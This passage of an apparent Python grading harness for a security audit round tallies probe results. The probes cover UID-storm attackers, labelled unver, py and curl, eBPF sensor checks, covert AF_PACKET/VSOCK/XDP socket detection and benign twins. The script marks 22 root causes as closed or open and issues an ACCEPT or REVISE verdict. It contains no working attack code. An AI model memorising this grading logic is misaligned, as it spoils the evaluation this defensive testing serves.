            f"guard.CORE_UID={sum(rc16['guard_acc'])}/6 & {sum(rc16['guard_rej'])}/4; Rust ABI->Wall->Responses={r1d01['rust_acc']}/6 & {r1d01['rust_rej']}/4; "
            f"shell_496_ok={rc16['shell_496_ok']}; residual <60000 refs={len(rc16['residual_hits'])}."
        ),
    }

    r1d02 = rust_parsed["L5R4-1D-02"]
    sc11 = c11_shared["sensor_c11"]
    sf11 = c11_shared["self_c11"]
    storm_ok = (
        (not r1d02["loss_10"]) and (not r1d02["loss_80"])
        and all("Sever" in r1d02[k] for k in ("unver_10", "py_10", "curl_10", "unver_80", "py_80", "curl_80"))
    )
    bpf_ok = bool(sc11["ok"]) and (sf11["blocked"] == 7) and bool(sf11["pid1_ok"]) and bool(sf11["daemon_ok"]) and (r1d02["covert_hits"] == 3)
    def_1d02 = storm_ok and bpf_ok
    all_results["L5R4-1D-02"] = {
        "defended": def_1d02,
        "passed": def_1d02,
        "root_cause_id": None if def_1d02 else "RC-17",
        "evidence": (
            f"UidStorm(1000) attackers: loss_10={r1d02['loss_10']}, loss_80={r1d02['loss_80']}, "
            f"10-eq=({r1d02['unver_10']},{r1d02['py_10']},{r1d02['curl_10']}), 80-rot=({r1d02['unver_80']},{r1d02['py_80']},{r1d02['curl_80']}); "
            f"C11 sensor ok={bool(sc11['ok'])} (sat1_ino={sc11['sat1_ino']}, sens={sc11['sens']}/1024); "
            f"C11 self blocked={sf11['blocked']}/7 (pid1={bool(sf11['pid1_ok'])}, daemon={bool(sf11['daemon_ok'])}); "
            f"Rust covert AF_PACKET/AF_VSOCK/AF_XDP={r1d02['covert_hits']}/3."
        ),
    }

    r1d03 = rust_parsed["L5R4-1D-03"]
    all_12 = list(r1d03["b10"]) + list(r1d03["b80"])
    pass_1d03 = all(v == "None" for v in all_12)
    all_results["L5R4-1D-03"] = {
        "defended": pass_1d03,
        "passed": pass_1d03,
        "root_cause_id": None if pass_1d03 else "RC-17",
        "evidence": f"UidStorm(1000) 6 benign twins (rsync/borg/thunderbird/git/firefox/ssh): 10-eq={r1d03['b10']}, 80-rot={r1d03['b80']} ({sum(1 for v in all_12 if v != 'None')}/12 collateral alerts).",
    }

    # Authoritative status of ALL 22 prior root causes (RC-01..RC-22)
    prior_rc_status = {
        "RC-01": "CLOSED" if r1a04["rc01_ok"] else "OPEN",
        "RC-02": "CLOSED" if r_mir["rc02_ok"] else "OPEN",
        "RC-03": "CLOSED" if py_shared["rc03_ok"] else "OPEN",
        "RC-04": "CLOSED" if all_results["L5R4-1B-03"].get("rc04_ok") else "OPEN",
        "RC-05": "CLOSED" if (all_results["L5R4-1B-03"].get("rc05_ok") and all_results["L5R4-1B-04"]["passed"]) else "OPEN",
        "RC-06": "CLOSED" if (all_results["L5R4-1C-01"]["defended"] and all_results["L5R4-1C-03"]["defended"]) else "OPEN",
        "RC-07": "CLOSED" if (r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4) else "OPEN",
        "RC-08": "CLOSED" if (storm_ok and bool(sc11["ok"])) else "OPEN",
        "RC-09": "CLOSED" if bpf_ok else "OPEN",
        "RC-10": "CLOSED" if all_results["L5R4-1E-03"]["passed"] else "OPEN",
        "RC-11": "CLOSED" if py_shared["rc11_ok"] else "OPEN",
        "RC-12": "CLOSED" if rc12_ok else "OPEN",
        "RC-13": "CLOSED" if all_results["L5R4-1B-01"]["defended"] else "OPEN",
        "RC-14": "CLOSED" if all_results["L5R4-1C-01"]["defended"] else "OPEN",
        "RC-15": "CLOSED" if (all_results["L5R4-1C-03"]["defended"] and all_results["L5R4-1C-04"]["passed"]) else "OPEN",
        "RC-16": "CLOSED" if all_results["L5R4-1D-01"]["defended"] else "OPEN",
        "RC-17": "CLOSED" if (storm_ok and all_results["L5R4-1D-03"]["passed"]) else "OPEN",
        "RC-18": "CLOSED" if all_results["L5R4-1E-02"]["defended"] else "OPEN",
        "RC-19": "CLOSED" if (all_results["L5R4-1B-01"]["defended"] and all_results["L5R4-1B-02"]["defended"] and all_results["L5R4-1B-04"]["passed"]) else "OPEN",
        "RC-20": "CLOSED" if (all_results["L5R4-1A-01"]["passed"] and all_results["L5R4-1A-02"]["defended"] and all_results["L5R4-1A-03"]["defended"]) else "OPEN",
        "RC-21": "CLOSED" if all_results["L5R4-1E-01"]["defended"] else "OPEN",
        "RC-22": "CLOSED" if (all_results["L5R4-1C-01"]["defended"] and all_results["L5R4-1C-02"]["defended"]) else "OPEN",
    }

    probe_records: list[dict[str, Any]] = []
    probes_defended = 0
    probes_broken = 0
    bt_passed = 0
    bt_total = 0
    for p in probes:
        r = all_results[p["id"]]
        rec = {
            **p,
            "defended": bool(r["defended"]),
            "passed": bool(r["passed"]),
            "root_cause_id": r.get("root_cause_id"),
            "evidence": r["evidence"],
        }
        probe_records.append(rec)
        if p["probe_type"] == "benign_twin":
            bt_total += 1
            if rec["passed"]:
                bt_passed += 1
        if rec["defended"]:
            probes_defended += 1
        else:
            probes_broken += 1

    new_rcs = build_new_root_causes(all_results)
    all_22_closed = all(v == "CLOSED" for v in prior_rc_status.values())
    verdict = (
        "ACCEPT"
        if (all_22_closed and probes_broken == 0 and bt_passed == bt_total and overlap == 0 and len(new_rcs) == 0)
        else "REVISE"
    )

    report = {
        "round": "Law5-R4",
        "commit": AUDITED_COMMIT,
        "verdict": verdict,
        "prior_rc_status": prior_rc_status,
        "total_probes": len(probe_records),
        "probes_defended": probes_defended,
        "probes_broken": probes_broken,
        "benign_twins_passed": bt_passed,
        "benign_twins_total": bt_total,
        "sha256_overlap_with_prior_318": overlap,
        "probes": probe_records,
        "new_root_causes": new_rcs,
    }
    out_path = Path(args.output)
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    print(f"\n[Law5-R4] Verdict: {verdict}")
    print(f"[Law5-R4] Prior RCs CLOSED: {sum(1 for v in prior_rc_status.values() if v == 'CLOSED')}/22 (OPEN: {[k for k, v in prior_rc_status.items() if v != 'CLOSED']})")
    print(f"[Law5-R4] Probes: {probes_defended}/{len(probe_records)} defended, {probes_broken} broken | Benign Twins: {bt_passed}/{bt_total}")
    print(f"[Law5-R4] SHA-256 overlap vs prior 318: {overlap}")
    print(f"[Law5-R4] New Root Causes: {[rc['id'] for rc in new_rcs]}")
    for rec in probe_records:
        mark = "PASS" if rec["defended"] else "BROKEN"
        print(f"  [{mark}] {rec['id']} ({rec['workstream']}, {rec['probe_type']}): {rec['evidence']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
